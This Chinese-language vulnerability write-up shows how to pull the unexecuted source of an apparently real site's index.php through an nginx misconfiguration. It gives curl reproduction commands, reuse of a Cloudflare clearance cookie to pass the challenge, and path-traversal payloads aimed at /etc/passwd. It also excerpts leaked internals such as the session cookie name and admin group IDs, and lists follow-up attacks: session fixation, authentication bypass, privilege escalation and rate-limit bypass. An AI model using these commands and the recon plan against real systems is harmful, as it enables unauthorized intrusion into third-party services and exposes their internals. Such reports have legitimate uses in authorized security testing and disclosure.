# nginx 未把 /index.php 交给 PHP-FPM → 前端控制器源码静态下发（Tuki 框架常量化泄露）

## 前置条件

- Web 根下存在 PHP 前端控制器 `/index.php`（多数老式 PHP 项目都是 index.php 做路由入口）。
- nginx 的 PHP 执行 location（`location ~ \.php$` 或 `location = /index.php`）**没有覆盖到这个精确路径**——源码和站点其它路由都是 PHP 正常执行，唯独该文件落进静态文件分支。
- 站点在 Cloudflare 后面时，需要真实浏览器过盾取得的 `cf_clearance`（绑定出口 IP + UA），后续所有请求必须沿用同一出口 IP 与 UA。
- curl 必须 `--noproxy '*'`（本机 TUN/全局代理会返回拦截页，造成假 200 或假 403）。需要锁源站/边缘时用 `--resolve <host>:443:<CF 边缘 IP>`。

## 复现（4 发）

```bash
UA='Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36'
CF='<真实浏览器过盾得到的 cf_clearance>'
T='https://<TARGET>'

# 0) 对照基线：同站其它路由必须由 PHP 执行并渲染页面
curl -sS --noproxy '*' -D - -o /tmp/base.html -H "User-Agent: $UA" -b "cf_clearance=$CF" "$T/login"
# 期望 200 / text/html / 数万字节执行后的页面

# 1) 定生死
curl -sS --noproxy '*' -D - -o /tmp/idx.php -H "User-Agent: $UA" -b "cf_clearance=$CF" \
  "$T/index.php" -w '\n%{http_code} %{size_download} %{content_type}\n'

# 2) Range 自证（静态文件才有 Range 语义）
curl -sS --noproxy '*' -D - -H "User-Agent: $UA" -b "cf_clearance=$CF" -H 'Range: bytes=0-49' "$T/index.php"

# 3) 阴性对照：随机 .php 与同目录其它 .php 必须 404
for p in /zzq9k2m4.php /config.php /login.php /admin/index.php /library/Tuki.php /index.php.bak; do
  curl -sS --noproxy '*' -o /dev/null -w "$p %{http_code} %{size_download}\n" \
    -H "User-Agent: $UA" -b "cf_clearance=$CF" "$T$p"
done
```

## 实测回显

第 0 发（对照）：`HTTP/2 200, 43775B, text/html, title=B2B Dashboard` —— 同站 PHP 正常。

第 1 发：

```
HTTP/2 200
content-type: application/octet-stream
content-length: 1092
etag: "6a16904a-444"
last-modified: Wed, 27 May 2026 03:35:06 GMT
accept-ranges: bytes
```

正文（节选，未执行）：

```php
<?php
define('APP_ENV_TEST', 'test');
define('APP_PATH', realpath(dirname(__FILE__) . DIRECTORY_SEPARATOR . '..' . DIRECTORY_SEPARATOR) . DIRECTORY_SEPARATOR);
define('LIB_PATH', APP_PATH . 'library' . DIRECTORY_SEPARATOR);
define('CONTROLLERS_PATH', APP_PATH . 'controllers' . DIRECTORY_SEPARATOR);
define('ATT_PATH', APP_PATH . 'attachments' . DIRECTORY_SEPARATOR);
define('COMPOSER_PATH', APP_PATH . 'vendor' . DIRECTORY_SEPARATOR);
define('USE_REGION', 0); define('USE_LANGUAGE', 0); define('USE_CURRENCY', 1); define('USE_SESSION', 1);
define('USE_SESSION_DB', 1); define('USE_ACL', 1); define('USE_WP', 0); define('USE_PUSHER', 1);
define('USE_SESSION_NAME', 'hitpoints_cpanel_id');
define('GUEST_USER_ID', 10000); define('SEAGM_USER_ID', 10001);
define('GUEST_GROUP_ID', 1); define('ADMIN_GROUP_ID', 4);
...
include LIB_PATH . 'Tuki.php';
```

第 2 发：`HTTP/2 206`，`content-range: bytes 0-49/1092`，正文 `<?php define('APP_ENV_TEST', 'test'); define('APP_`。

第 3 发：`/zzq9k2m4.php` → 404/555B（nginx 默认页）；`/admin/index.php`、`/api/index.php`、`/merchant/index.php`、`/login.php`、`/upload.php`、`/cron.php`、`/config.php`、`/db.php`、`/info.php`、`/library/Tuki.php` → 404/555B；`/index.php.bak`、`/index.php.orig`、`/index.php.txt`、`/index.php.phps`、`/.env`、`/.git/config`、`/phpinfo.php` → Cloudflare WAF 403/4831B（blocked，非应用阴性）。

## 判据（同时成立才算）

1. 状态 200，`Content-Type: application/octet-stream`（或 text/plain），**不是** text/html；
2. 正文是未执行 PHP 源码（`<?php`、`define(`、`include`），不是执行后的页面；
3. 加任意 query（`?r=order/index`、`?x=1`、`?r=index`）正文**逐字节一致**，`cf-cache-status: DYNAMIC`（排除缓存伪造与 query 参与渲染）；
4. 随机 `.php` 负控 404，且父目录/框架目录的 `.php` 也 404 —— 证明是「真实存在的单文件被静态直出」，不是任意文件读取、也不是 catch-all 兜底；
5. 可选硬证据：`Range: bytes=0-49` 返回 206 + `content-range`。

## 泄露的价值（侦察素材）

- 框架：自研 **Tuki**（`include LIB_PATH . 'Tuki.php'`）。
- 目录布局：`APP_PATH` = 当前文件父目录的上一级 ⇒ Web 根之上是项目根；`library/ controllers/ vendor/ attachments/` 与其平级（均 404，不在 Web 根内）。
- 会话：`USE_SESSION_NAME = 'hitpoints_cpanel_id'`、`USE_SESSION_DB=1`（会话存 DB）、`USE_ACL=1`、`USE_PUSHER=1`。
- 身份/ACL 常量：`GUEST_USER_ID=10000`、`SEAGM_USER_ID=10001`、`GUEST_GROUP_ID=1`、`ADMIN_GROUP_ID=4` —— 后台权限模型是整数 group id，值得测枚举与越权。
- 环境：`APP_ENV_TEST='test'`，说明存在测试分支/测试环境代码，注意寻找测试入口或测试域名。
- 后续面：按该 cookie 名做会话预测/固定化测试；按 `/login/do` 登录面测认证绕过与限频（同站已确认 `%2f` 编码绕限频）。

## 边界（未能升级）

- 路径穿越被 nginx 归一化封死：`/js/%2e%2e/%2e%2e/index.php` 归一后仍是同一份 1092B；`/js/..%2f..%2findex.php`、`/index.php%2f../../etc/passwd`、`/css/..%2f..%2f..%2fetc%2fpasswd` → 400/155B；`/%2e%2e/...` → 43775B 登录页 ⇒ **未越出 Web 根**。
- 只泄露这一个前端控制器文件；无 DB 凭据、无密钥、无用户数据 ⇒ 定级 medium，**不要**据此判 RCE 或数据泄露。
- 泄露内容本身可作为后台结构情报，为后续垂直越权/认证绕过提供精确靶点。

## 失败时的常见原因

| 现象 | 含义 / 下一步 |
|---|---|
| 403 + 约 5.5KB + `cf-mitigated: challenge`（Just a moment） | 盾没过。重取 `cf_clearance`，出口 IP 与 UA 必须与取盾时一致 |
| 200 + text/html + 登录页 | PHP 正常执行了 `/index.php`，本缺陷不成立 |
| 404 + 555B（nginx 默认页） | 该路径不存在；改试 `/public/index.php`、`/app/public/index.php`、`/web/index.php` 或其它入口名 |
| 200 但长度随 query 变化 | 命中的是路由/缓存/兜底页，不是静态文件 |
| 200 但正文是 HTML 拦截页 | 忘加 `--noproxy '*'`，或走的是代理出口 |